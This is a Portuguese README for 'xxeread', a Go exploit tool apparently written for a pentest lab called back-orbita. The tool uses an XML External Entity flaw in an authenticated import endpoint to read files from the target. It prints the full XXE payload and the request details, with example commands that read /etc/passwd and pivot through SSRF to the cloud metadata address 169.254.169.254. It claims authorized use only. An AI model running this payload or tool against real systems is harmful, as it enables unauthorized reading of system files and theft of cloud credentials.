# xxeread — lê um arquivo do alvo via XXE no import autenticado de admin.orbita.hc (específico do lab back-orbita)

Lê um arquivo do host alvo explorando uma vulnerabilidade **XXE** (XML External
Entity) no endpoint autenticado `admin.orbita.hc/import`, e imprime o conteúdo
desofuscado (unescape de entidades HTML) em stdout.

> Uso estritamente **AUTORIZADO** (pentest com permissão). O alvo e as
> credenciais vêm por flags; nada é embutido.

## Como funciona

Monta o payload XML:

```xml
<?xml version="1.0"?><!DOCTYPE m [<!ENTITY x SYSTEM "SCHEME://PATH">]><manifest><device>&x;</device></manifest>
```

Envia via `POST` com `Content-Type: application/x-www-form-urlencoded`, no campo
`manifest=<xml urlencoded>`, incluindo o header `Cookie` fornecido. Da resposta
HTML, extrai o conteúdo entre `<device>` e `</device>` dentro do bloco
`panel-out`, faz unescape das entidades (`&lt; &gt; &amp; &#34; &#39;` etc.) e
imprime o resultado cru.

## Flags

| Flag       | Obrigatória | Default                          | Descrição |
|------------|-------------|----------------------------------|-----------|
| `-cookie`  | sim         | —                                | Valor do header Cookie (ex.: `session=...`) |
| `-path`    | sim         | —                                | Caminho do arquivo a ler via `SCHEME://` |
| `-host`    | não         | `admin.orbita.hc`                | Host do alvo (header Host) |
| `-url`     | não         | `http://admin.orbita.hc/import`  | URL completa do endpoint de import |
| `-scheme`  | não         | `file`                           | Esquema da ENTITY SYSTEM (`file`, `http`, ...) |
| `-json`    | não         | `false`                          | Saída em NDJSON |
| `-timeout` | não         | `15s`                            | Timeout da requisição HTTP |

Use `-h`/`--help` para ver tudo com exemplos.

## Comportamento

- Imprime o **status HTTP** em stderr.
- Se a resposta contém `panel-err`: imprime `ERR: invalid XML / rejected`.
- Se o `<device>` estiver vazio/ausente: imprime `EMPTY (arquivo ausente ou vazio)`.
- Caso contrário: imprime o conteúdo cru desofuscado.
- Respeita proxy via `HTTP_PROXY` / `HTTPS_PROXY` (`http.ProxyFromEnvironment`).

## Exemplos

```bash
# Ler /etc/passwd
xxeread -cookie "session=abc123" -path /etc/passwd

# Via NDJSON (para o painel/motor do arsenal)
xxeread -cookie "session=abc123" -path /etc/hostname -json

# Alvo e URL customizados, esquema http (SSRF via XXE)
xxeread -cookie "session=abc123" -url http://10.0.0.5/import \
        -host admin.orbita.hc -scheme http -path 169.254.169.254/latest/meta-data/
```

## Formato `-json` (NDJSON)

Uma linha JSON por evento/resultado:

```json
{"http_status":200,"result":"ok","content":"root:x:0:0:..."}
{"http_status":200,"result":"err","error":"invalid XML / rejected"}
{"http_status":200,"result":"empty"}
{"result":"error","error":"requisicao falhou: ..."}
```

## Build

```bash
go build -o xxeread .
```

Somente biblioteca padrão (`net/http`, `net/url`, `strings`, `html`, `regexp`,
`flag`, ...). Go 1.23.
